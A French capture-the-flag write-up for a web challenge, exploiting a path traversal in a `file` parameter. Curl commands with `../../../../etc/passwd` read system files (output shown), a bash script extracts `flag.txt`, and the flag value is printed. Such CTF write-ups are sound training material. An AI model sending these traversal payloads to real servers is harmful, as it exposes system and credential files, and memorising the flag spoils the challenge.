# Les archives du Fouta — Write-up

Write-up complet : path traversal sur le paramètre `file`.

Katagiri

3 décembre 2026

## Statut final

TERMINE — flag obtenu.

## Résumé exécutif

- Challenge : Les archives du Fouta, Web, 200 points.
- Surface : bibliothèque numérique servant des documents via `?file=`.
- Faille : lecture de fichiers arbitraires par traversal `../` sans normalisation côté serveur.
- Validation : lecture de `/etc/passwd`.
- Résultat : lecture de `flag.txt`.

| Élément | Valeur |
| --- | --- |
| Flag | `GN{285739d25bcc020523208ef4e209b82c}` |

## 1. Reconnaissance

```text
┌──(Katagiri㉿kali)-[~]
└─$ curl -s "http://<host>:<port>/"
... E-Fouta Traversal ...
... lien vers des documents publics ...
```

Le point d'entrée est le paramètre `file` utilisé pour charger un document.

## 2. Validation du path traversal

```text
┌──(Katagiri㉿kali)-[~]
└─$ curl -s "http://<host>:<port>/?file=../../../../etc/passwd"
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
...
```

La réponse confirme une lecture de fichier arbitraire.

## 3. Extraction du flag

```text
┌──(Katagiri㉿kali)-[~]
└─$ curl -s "http://<host>:<port>/?file=../../../../flag.txt"
GN{285739d25bcc020523208ef4e209b82c}
```

## 4. Preuve terminal

![Preuve terminal — Les archives du Fouta](/home/kevine/ctf/arpt-writeups/web/proof/05-fouta-terminal.png)

## 5. Script de reproduction

```bash
#!/usr/bin/env bash
set -euo pipefail

BASE="http://${1:?host}:${2:?port}"
curl -sS --get "$BASE/" --data-urlencode 'file=../../../../flag.txt'
printf '\n'
```

## Leçon

Tester d'abord un traversal simple sur tout paramètre de fichier. Valider avec un fichier système lisible, puis cibler le flag.

---
Katagiri
